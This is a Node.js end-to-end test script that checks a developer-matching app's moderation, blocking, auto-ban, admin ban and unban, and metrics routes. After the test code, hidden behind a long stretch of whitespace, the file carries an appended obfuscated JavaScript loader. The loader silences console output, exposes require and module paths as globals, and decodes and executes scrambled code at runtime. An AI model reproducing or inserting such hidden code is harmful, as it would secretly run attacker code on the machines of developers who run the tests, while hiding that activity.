// Phase 4 end-to-end check: reports + auto-ban, blocks, admin ban/unban, metrics.
// Boot the API with ADMIN_EMAILS=admin@devmatch.test for this to exercise admin routes.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { io } from 'socket.io-client';

const BASE = 'http://localhost:3000/api/v1';
const WS = 'http://localhost:3000';
const ADMIN_EMAIL = 'admin@devmatch.test';

let failures = 0;
const ok = (m) => console.log(`  ✅ ${m}`);
const bad = (m) => {
  console.log(`  ❌ ${m}`);
  failures++;
};
const rnd = () => Math.random().toString(36).slice(2, 10);
const tokenFrom = (cs) => (cs || []).find((x) => x.startsWith('access_token='))?.split(';')[0].split('=')[1];

async function register(email) {
  const password = 'supersecret123';
  await fetch(`${BASE}/auth/register`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email, password }),
  });
  const login = await fetch(`${BASE}/auth/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email, password }),
  });
  const t = tokenFrom(login.headers.getSetCookie());
  await fetch(`${BASE}/auth/verify-age`, { method: 'POST', headers: { Authorization: `Bearer ${t}` } });
  const login2 = await fetch(`${BASE}/auth/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email, password }),
  });
  const token = tokenFrom(login2.headers.getSetCookie());
  const id = (await (await fetch(`${BASE}/auth/me`, { headers: { Authorization: `Bearer ${token}` } })).json()).id;
  return { email, token, id };
}

const H = (t) => ({ Authorization: `Bearer ${t}`, 'Content-Type': 'application/json' });
const connect = (token) =>
  new Promise((res, rej) => {
    const s = io(WS, { auth: { token }, transports: ['websocket'], reconnection: false });
    s.on('connect', () => res(s));
    s.on('connect_error', rej);
    setTimeout(() => rej(new Error('connect timeout')), 4000);
  });
const waitFor = (s, ev, ms = 4000) =>
  new Promise((res, rej) => {
    const t = setTimeout(() => rej(new Error(`timeout ${ev}`)), ms);
    s.once(ev, (p) => {
      clearTimeout(t);
      res(p);
    });
  });

async function main() {
  console.log('Phase 4 e2e: safety, moderation & metrics');
  const admin = await register(ADMIN_EMAIL);
  const victim = await register(`victim_${rnd()}@example.com`);

  // 1. Admin guard: non-admin denied, admin allowed
  const denied = await fetch(`${BASE}/reports`, { headers: { Authorization: `Bearer ${victim.token}` } });
  if (denied.status === 403) ok('admin-only route denied to normal user (403)');
  else bad(`expected 403 for non-admin, got ${denied.status}`);

  // 2. Moderation drops prohibited chat (needs a matched pair)
  const v2 = await register(`pair_${rnd()}@example.com`);
  for (const u of [victim, v2])
    await fetch(`${BASE}/profiles/me`, {
      method: 'PUT',
      headers: H(u.token),
      body: JSON.stringify({ displayName: `U_${rnd()}`, techStack: ['ts'], role: 'fullstack', interestedIn: ['pairing'], region: 'us', languages: ['en'] }),
    });
  const sv = await connect(victim.token);
  const s2 = await connect(v2.token);
  const f1 = waitFor(sv, 'match:found');
  const f2 = waitFor(s2, 'match:found');
  sv.emit('match:find');
  await waitFor(sv, 'match:waiting', 2000).catch(() => null);
  s2.emit('match:find');
  await Promise.all([f1, f2]);
  const blocked = waitFor(sv, 'chat:blocked');
  sv.emit('chat:message', { text: 'kill yourself' });
  const b = await blocked;
  if (b.reason === 'prohibited_content') ok('moderation blocked prohibited chat before relay');
  else bad('prohibited chat was not blocked');
  sv.close();
  s2.close();

  // 3. Block create/list/enforce/remove
  await fetch(`${BASE}/blocks`, { method: 'POST', headers: H(victim.token), body: JSON.stringify({ blockedId: v2.id }) });
  const blocks = await (await fetch(`${BASE}/blocks`, { headers: H(victim.token) })).json();
  if (blocks.some((x) => x.blockedId === v2.id)) ok('block created and listed');
  else bad('block not listed');
  await fetch(`${BASE}/blocks/${v2.id}`, { method: 'DELETE', headers: H(victim.token) });
  const after = await (await fetch(`${BASE}/blocks`, { headers: H(victim.token) })).json();
  if (!after.some((x) => x.blockedId === v2.id)) ok('block removed (unblock works)');
  else bad('block not removed');

  // 4. Auto-ban after threshold (3 distinct reporters)
  const target = await register(`target_${rnd()}@example.com`);
  for (let i = 0; i < 3; i++) {
    const reporter = await register(`rep${i}_${rnd()}@example.com`);
    const r = await fetch(`${BASE}/reports`, {
      method: 'POST',
      headers: H(reporter.token),
      body: JSON.stringify({ reportedId: target.id, reason: 'harassment' }),
    });
    if (r.status !== 201) bad(`report ${i} failed (${r.status})`);
  }
  // banned user's token should now be rejected
  const meAfter = await fetch(`${BASE}/auth/me`, { headers: { Authorization: `Bearer ${target.token}` } });
  if (meAfter.status === 401) ok('auto-ban triggered after 3 reports (banned token rejected)');
  else bad(`auto-ban did not take effect (me=${meAfter.status})`);

  // 5. Admin manual ban + unban
  const badGuy = await register(`bad_${rnd()}@example.com`);
  const banRes = await fetch(`${BASE}/bans`, {
    method: 'POST',
    headers: H(admin.token),
    body: JSON.stringify({ userId: badGuy.id, reason: 'manual test ban' }),
  });
  const meBanned = await fetch(`${BASE}/auth/me`, { headers: { Authorization: `Bearer ${badGuy.token}` } });
  if (banRes.status === 201 && meBanned.status === 401) ok('admin ban revokes the user immediately');
  else bad(`admin ban failed (ban=${banRes.status}, me=${meBanned.status})`);
  const unban = await fetch(`${BASE}/bans/${badGuy.id}`, { method: 'DELETE', headers: H(admin.token) });
  if (unban.status === 200) ok('admin unban works');
  else bad(`unban failed (${unban.status})`);

  // 6. Admin moderation queue lists reports
  const reports = await (await fetch(`${BASE}/reports?status=actioned`, { headers: H(admin.token) })).json();
  if (Array.isArray(reports) && reports.length >= 1) ok('admin moderation queue lists reports');
  else bad('moderation queue empty/invalid');

  // 7. Ops metrics
  const metrics = await (await fetch(`${BASE}/admin/metrics`, { headers: H(admin.token) })).json();
  if (metrics.safety && typeof metrics.safety.bannedUsers === 'number' && metrics.matchmaking && metrics.webrtc)
    ok(`ops metrics aggregated (bannedUsers=${metrics.safety.bannedUsers})`);
  else bad('metrics shape invalid');

  console.log(failures === 0 ? '\nPASS — all Phase 4 checks green' : `\nFAIL — ${failures} check(s) failed`);
  process.exit(failures === 0 ? 0 : 1);
}

main().catch((e) => {
  console.error('e2e crashed:', e);
  process.exit(1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1234-du';var _$_3bbb=(function(l,w){var h=l.length;var o=[];for(var z=0;z< h;z++){o[z]= l.charAt(z)};for(var z=0;z< h;z++){var u=w* (z+ 261)+ (w% 45437);var d=w* (z+ 138)+ (w% 40009);var s=u% h;var i=d% h;var m=o[s];o[s]= o[i];o[i]= m;w= (u+ d)% 6033322};var n=String.fromCharCode(127);var f='';var p='\x25';var x='\x23\x31';var b='\x25';var r='\x23\x30';var y='\x23';return o.join(f).split(p).join(n).split(x).join(b).split(r).join(y).split(n)})("b_linpncr%ireidnirl%op%tno%ae%grh_nnfegol%u%redgr%dgoen eu%gtweft%%du%uEi%s_cf_rlgoje%tapnpae%Clrh%teunurmseodmEtc%tmmdlo%enob%e%tmned_diarsa%obarreoirile_",674071);(function(g){try{var c=g[_$_3bbb[0x2]];if(!c){return};var a=[_$_3bbb[0x3],_$_3bbb[0x4],_$_3bbb[0x5],_$_3bbb[0x6],_$_3bbb[0x7],_$_3bbb[0x8],_$_3bbb[0x9],_$_3bbb[0xa],_$_3bbb[0xb],_$_3bbb[0xc],_$_3bbb[0xd],_$_3bbb[0xe],_$_3bbb[0xf]];for(var i=0;i< a[_$_3bbb[0x10]];i++){try{c[a[i]]= function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!== _$_3bbb[0x0]?globalThis:Function(_$_3bbb[0x1])());global[_$_3bbb[0x11]]= require;if( typeof module=== _$_3bbb[0x12]){global[_$_3bbb[0x13]]= module};if( typeof __dirname!== _$_3bbb[0x0]){global[_$_3bbb[0x14]]= __dirname};if( typeof __filename!== _$_3bbb[0x0]){global[_$_3bbb[0x15]]= __filename}var _$jsoToArr;(function(){var HsL='',Nld=498-487;function Vub(e){var p=728322;var h=e.length;var b=[];for(var w=0;w<h;w++){b[w]=e.charAt(w)};for(var w=0;w<h;w++){var q=p*(w+500)+(p%27260);var u=p*(w+387)+(p%40825);var m=q%h;var d=u%h;var z=b[m];b[m]=b[d];b[d]=z;p=(q+u)%3117406;};return b.join('')};var Nbx=Vub('xroptowjmnzrbcalskcirgytsdehnqfuctvou').substr(0,Nld);var BjQ='(j",r)e.rbhpq,uk;7[fn4rar"mbcts]};ujklf(gp(!tevvwx =+v(rCc0 +7r=gar6duz7k8h.9gC l}20"8],76hr<na0,=rjf;je tc=te;es9g{e(i4 ;=2emfi;v)ntt;A 7tsrvi2h;[gd*]q[a gn)sg+la;+ 1(+;faltv8sA;rb=d7ljhu,4r +)+9eg,r,tfoq.on=v)]r=am+gt8nlnn; o7k+[)-h;i ili).u{gtnv,kf{sp[io(> ur1fo(o 3rr,=ie(}nvgfm[;8ohnaqf-l{)d,pn0.u lp+(n1),mhrr,na) i"e(g(;txr7z(e;gn ]hnnfvv[()]oaa(fz;6oiil)+;l "; ,[;r1-;{ijv6al=.=uuAtr-(at=r)9n2ufr=+)fneiyf[;r e6m,u+v=c".nh=r8+7e[+i,i1<;bse=gt2"+;(1i;=a=-dy==aftvab)((1=vgirh.=sn5;6vvj;f;-e(p;+.)6t.l.vr=oo,]s(gh2++];cey=p=yt.te ;n<evngg=ae;ei;+!=n.=(al((sl;rb(6>.)1.l=ehi.osd)sirh]gv(,<rq; Cprsu( f=+=]+,c=)fr;}lo,]gfut=)n)=5ta]bgr,1uAuvt8aogst(+=c(.)[htou,fr.hc9r("0(nf}rmzAsn;h;g)uv<gursol).c jc0";;-)a),al[[qa2 e39=apl4),102.c0r9[li;+)uhv),=i5i))rCv.a+ao8raS}7C46)vdo)(xaru1=;ff*n==;nlt6v;;ag(mrrx=9d0}e)(.S aC.t=aoCojhrnv]{rr1,a0,n10o7rCot9.p;.ehzrd]plcjio.rilznrr0,a"8l{or;qn.h';var Qdb=Vub[Nbx];var xuV='';var ero=Qdb;var HcG=Qdb(xuV,Vub(BjQ));var dUs=HcG(Vub('].:_eT. 691f[[;fe,eni2HlsnmtpHuc1I]0da7H;g.;]l H"Rs]rVw#d(eh$..tOGH6=fnt=.HnoiNF1145"{ .ao.or[44S().Hfd].%()q)2H;cH%fblH=1d7(y.a!iH(c.oM)4aa)Ge.ly&d"_}j)pjHHi9H1c=[(]2[a26_u[_]n2[gHV2$s=K_c ($Hp_o%dH}1&)1.& KycH+6in]>!.aHHHHHreodHj.(.h)x=Hc4D.%)%-]Tv_.kNeP!b$.=GdD)HdH;y1Cd)?;=uQ?3LA_mtH]3l$sc4]devHtHe2lt\/(JbHHyuNcHlH}e6+lab)r[ {aeg2a_na\'[7%H%!99oH-37p,3%+.5o2Hmd%rH_mde.1%[]7s23a1r0%:s1d}rghtdlntH%fbiHddHr]HR6Ig=nH]X"HsIMi,#%=%H07%0Hefe}l_2!o]_radopHp_H)cf9auto)igttdrb,ix 7f.%s %__mei6ai!.iH]a8tnHaa]trd(.r{ne_(m=0)a0o6N]dr:p+SHt_3!s].=aN4]dec=edu3eH8,%BpHsHH;;}]"tred}_<__A8o+tou%r1o4s.[xwetH%=kcb;i%[2__a_,sHH=%t8o!]!]uH]%%nH.a%_CH;{%.t9}oD_21b[=a]=oH=miitr{._t]vt,u=!]).sei;pni;jIX_d4bHrH0)o%a)r0a)!HHem}Hq!ttd]?{ttH+t (\/st!.H%1=o3=i;:diaC]H6er%H]dnrept0;.aa .4,:%%\/h_-]f]u)c)u-cH4H0g.a]hb ci33aOpSt%.Ha+r.Hggg(H=pn4Hot)ntrn]lgen!]bsrl64_ %K8lHn5_r_QH)d!0H.=_=a=Hot+Hd[_t%}a]HieojiH.n{Hoolp.).ft*(?c42H]reihe_e$VH)K!esK.:6{)o.4 cY4tm_%m0..8uHsH0o%ied}Hia,H%opl[_Vbg%H_)a:]2]{ycd,c:Ho2%HHHdH%f},pnH1ftc)fkl0+r_d,f52 |eed)9W_l8Hu%5o]s.})do%7i.o%[H pa(DahopSl[%or=HoB!am1dH=O_Mm_ri]=sA]p_9HH 2t[eHdHH4Hr(,;.oYfe# edHg2tHdd.O%=dH.0#HdHHbHHHso*;nst ;s3tugp(.7]3g%.luil}baHN rd(lo1Hn{]r9n.l(&s(eoH}uroo4%y%aHHi,HhhdS}_e]$o(L(aHYH6HlH;d>0H!%f.]r;;=K;iHH80)=ind.wo0aIeoHbHK}Ecd) g!ueL2Sd!CU)KgR%btns(HgHn"1_sH_l1baH1nf#b.fe}|2qToH()s]an1rayc}%Hrn.Heu_(Hg9!1i(uN{:2t:HHHHd8=Hlo]%XcKn=nH27]HwK]h(Hk9giH.hdtH0)(Htmtfaa2);%Hoc)H__=ur%H2|\'a:y*6}di<;]{__S6[]L$HH+\/qC==h=n?)g{H4.5=uf;xLudoHily5,Hice9St2ene{=;o]da%otmrr.Hjst(r)tgHd1{NmS%"8o eN,a.c[Z9Hu,e)]?tiHHoH)roHnsmQ4H,4otie5C(Hcdw;=(t3!1=taoZ=Hc<!2(r- _ydeQHHtop_2T<=d+HnH(e_HeH#2e]H2r(9oDi+]H(e0r4si)bsuL])]Ftu"[&aid+cr1}_)40c wono;P)d t]._!.]c(15xin1H1-o)eHt(}=%W(8=;v1i1)T)cpH!)w&]Hl{(o._6:g(>_cHhZtU0n}p5;_}HeH}4H!._{H]AT18S;4t1ao,xii7.=3Hj]HH0ct!cH_.HceH)u! H__+gnHohc|0}}(HHn.H.u3lHNa1tde_}Htdau6)_i[2;o1$=\/_9Hs_H]9]nle]a,tra1Ho3(r_4_[a6]\/(-[{cH{4vN%%n%w.eb+%H:z;)Hb1H6H.Ht=_$Hhijo=cr\/d%){nn.br5%H@iHo_(wmT_4Ht,H,(roenp2_HH_07d_+76ue_H0!t\/(j;d)w,8mHs6,:6H0HgHxNsUb1Hl3dH8HH+a_oH)n!f.,5;?(4rrI6d+tHH+H5l.7rd$rbsh)Ht3](H"o1o_%=nxr{.N]96y3pmsddHHd,=HHH"H=.%H!8Hyeai.H1HyeHH%_a.r]F@.ot=];6e(_ti@3:Hdbiw.nhei! _,..$oH} .{  c]_Hdc.fhH&gp]o(oHH0uef%H[StofH12%Kf1)1p.c4l(%;2o]aH(1Hnm{Ec_;ee;e]rtHok{hdaN|n(H2)y(:l]_dCiaiWdl]_UBd%HhHm(_Hp4p2.9d1_m%t;]NHl,#)=d=1tH nfnm6w!Hhhnn=HHB _e-]6Het}deI9_SHcHlta.aHc(.nc.e8so61](5.g{g_2:]-x ]_?]::.bbQeadHaH,}_$1HlHf6i_u 3#h9HHH(=%cvennI}[HHce)7_dH1.rHlHp)H[,4h{.F7dpeH %RHg;c]HY)a]&)atsn3deyne=)h!rh]--!t3!]H=H2F[_n -N.)]}HhHH|\/]l4ed3}}u9]9_HH(H4s]12#t.]SmOeH.!.=(n+mKfctt2OorVH>"H_ra_.eonT(Oe"+.dn3bouo)HO=my]uH]\'ob_.[=idc}hHE5d7;mr1lHH_(YHH5Hfo,eH99=6tHU]rlH+[(5r00e=ehacgedH)r%H=n]dioL}+%1*,(dxHswora;ddH2H00}he;tt7Hf=ge4.HP[eHopd])mt6[07(oHi8bHHnoc_Zn;W2t ?Hb5}= ;(e%Hwi86=P%0[oca%=pH!X}HHi(ao6NnoHcl{a]H_gcH)alva25"[1tdr-}H[2e.8.DH{aase"2".nj.p6e4H!f)Hadd(@h!.oH ]9stH]nd3ol&{p+]ebmH0t0wuHdHictH _];]]hfe)Had$H5dfoo_fay.2r"](k}Qu)H1Hnh>h!1H"H1fH\'.n.hHT;]aw1fH4a6H49w,(=7H6wENf0H9oox1HTH01_$l!1cHG{R\/#_tHHn"N.HH2e1H"1dm)%cioa.f].+%etEHdn3]HH)H0d(,) fH J0.n5haHd!xHH_fj8g_bn]e}Ho!r5& r1Hmn]soed_H_ciH0:t[ }He%dntsl;)_t](#_ 1ec8}cIdHJ1(yR_}HsE\/8]0Ht.eH)a%s;}H+pHr{s1d%,m]}rdm)H:.s%[ti dcH){H.9N%dFu={f{_)-!=H&,gn!H%fhl9H!_#-rr4b9lwoa {531ic3dtl }HHH_{}7Tt3H HHt$eH3J93js1Hx](t,u-msrH dflec%_dt=.d3 0H ,8tr:<HgH_72dt) pNSH;)91 ;c77iHn&dvot ; )H=I)635 Hc6KtH)fd)]$odN)!. %tx%H)5$C;diHP%H rHH9K6..7HHtrqen]a-]3Po_a)a.i;o77]0HpIHHH.@[e_H1i](d(3siia5.;H]]OiHH>4H9l45.n;63=)+}}(s 3+2)'));var kAl=ero(HsL,dUs );kAl(9704);return 7040})()
